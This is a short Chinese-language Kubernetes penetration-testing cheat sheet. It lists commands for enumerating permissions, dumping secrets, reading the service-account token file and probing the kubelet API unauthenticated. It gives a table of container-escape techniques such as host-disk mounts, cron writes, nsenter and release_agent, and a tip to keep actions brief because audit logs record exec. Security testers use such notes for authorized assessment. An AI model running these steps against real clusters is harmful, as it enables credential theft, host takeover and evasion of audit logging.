# Kubernetes 渗透

## 入口

先看能做什么，再找 secrets 与逃逸。

```bash
kubectl auth can-i --list
kubectl get secrets -A
```

## 命令

| 目标 | 命令 |
|---|---|
| 权限清单 | `kubectl auth can-i --list` |
| 列 pod | `kubectl get pods -A` |
| 进容器 | `kubectl exec -it POD -- sh` |
| 读 secrets | `kubectl get secret NAME -o jsonpath='{.data}'` |
| 服务账号 token | `cat /var/run/secrets/kubernetes.io/serviceaccount/token` |
| kubelet 未授权 | `curl -k https://NODE:10250/pods` |
| 列镜像 | `kubectl get pods -A -o jsonpath='{.items[*].spec.containers[*].image}'` |

## 判据

| 判据 | 通过标准 |
|---|---|
| 有权限 | `can-i --list` 非空 |
| 拿到 secrets | base64 解码有内容 |
| 逃逸成功 | `hostname` 变宿主机名 |

## 产出

一句结论 + 权限集（`kubectl auth can-i --list`）+ 逃逸路径 + 宿主可达面。

## 失败模式

RBAC 限定 `pods/exec`，无权限即拒。

PSA 拦 `privileged`，先看命名空间标签。

审计日志记录 exec，动作要短。

## 边界

只在授权集群内操作。
## 逃逸路径

| 条件 | 方法 |
|---|---|
| `privileged: true` | 挂宿主盘 `mount /dev/sda1 /mnt` |
| `hostPath: /` | 写 `/etc/cron.d/x` |
| `hostPID: true` | `nsenter -t 1 -m -u -i -n sh` |
| `SYS_ADMIN` | cgroup `release_agent` |
| `SYS_PTRACE` | 注入宿主进程 |
| 挂 docker.sock | `chroot /host` |

